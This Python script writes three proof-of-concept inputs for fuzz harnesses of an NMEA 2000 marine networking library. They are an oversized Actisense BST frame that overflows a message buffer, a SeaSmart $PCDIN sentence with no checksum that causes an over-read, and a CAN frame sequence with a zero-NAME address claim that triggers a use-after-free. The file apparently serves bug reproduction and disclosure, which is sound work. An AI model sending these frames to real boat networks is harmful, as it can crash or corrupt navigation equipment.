#!/usr/bin/env python3
"""Write the three proof-of-concept inputs next to this script.

  actisense_overflow.bin   one Actisense BST frame whose frame length is larger than
                           header + declared data length (input of fuzz_actisense)
  seasmart_overread.txt    a $PCDIN sentence without the '*' checksum delimiter
                           (input of fuzz_seasmart)
  devicelist_uaf.bin       CAN frames from one source: any PGN, then an ISO address claim
                           with NAME 0, then any PGN again (input of fuzz_can: mode byte +
                           13-byte frames). The first two frames are enough; the use
                           after free happens while the address claim is handled.
"""
import pathlib
import struct

HERE = pathlib.Path(__file__).resolve().parent


def actisense_overflow() -> bytes:
    # data-type (0x93) frame: prio, PGN (3), destination, source, time (4), data length
    body = bytes([6]) + (129794).to_bytes(3, "little") + bytes([255, 65]) + struct.pack("<I", 1234)
    body += bytes([200])          # declared data length: below tN2kMsg::MaxDataLen (223)
    body += b"A" * 244            # but the frame carries 244 bytes of data
    payload = bytes([0x93, len(body)]) + body            # frame length byte = 255
    payload += bytes([(256 - sum(payload) % 256) % 256])  # one-byte checksum
    return b"\x10\x02" + payload.replace(b"\x10", b"\x10\x10") + b"\x10\x03"


def seasmart_overread() -> bytes:
    # a complete-looking sentence with the "*HH" checksum dropped
    return b"$PCDIN,01F010,0000AC05,23,0110277FFF7FFFFD"


def can_frame(can_id: int, data: bytes) -> bytes:
    return struct.pack("<I", can_id) + bytes([len(data)]) + data.ljust(8, b"\xff")


def can_id(prio: int, pgn: int, src: int, dst: int = 255) -> int:
    pf = (pgn >> 8) & 0xFF
    ps = (pgn & 0xFF) if pf >= 240 else dst
    return (prio << 26) | (((pgn >> 16) & 1) << 24) | (pf << 16) | (ps << 8) | src


def devicelist_uaf() -> bytes:
    src = 0x23
    heading = bytes([0x01, 0x10, 0x27, 0xFF, 0x7F, 0xFF, 0x7F, 0xFD])       # PGN 127250
    out = bytes([1])                                                          # harness mode: listen and node
    out += can_frame(can_id(2, 127250, src), heading)                         # reserves an unnamed entry
    out += can_frame(can_id(6, 60928, src), bytes(8))                         # address claim, NAME 0
    out += can_frame(can_id(2, 127250, src), heading)                         # next message from that source
    return out


def main() -> None:
    for name, data in (("actisense_overflow.bin", actisense_overflow()),
                       ("seasmart_overread.txt", seasmart_overread()),
                       ("devicelist_uaf.bin", devicelist_uaf())):
        (HERE / name).write_bytes(data)
        print(f"{name}: {len(data)} bytes")


if __name__ == "__main__":
    main()
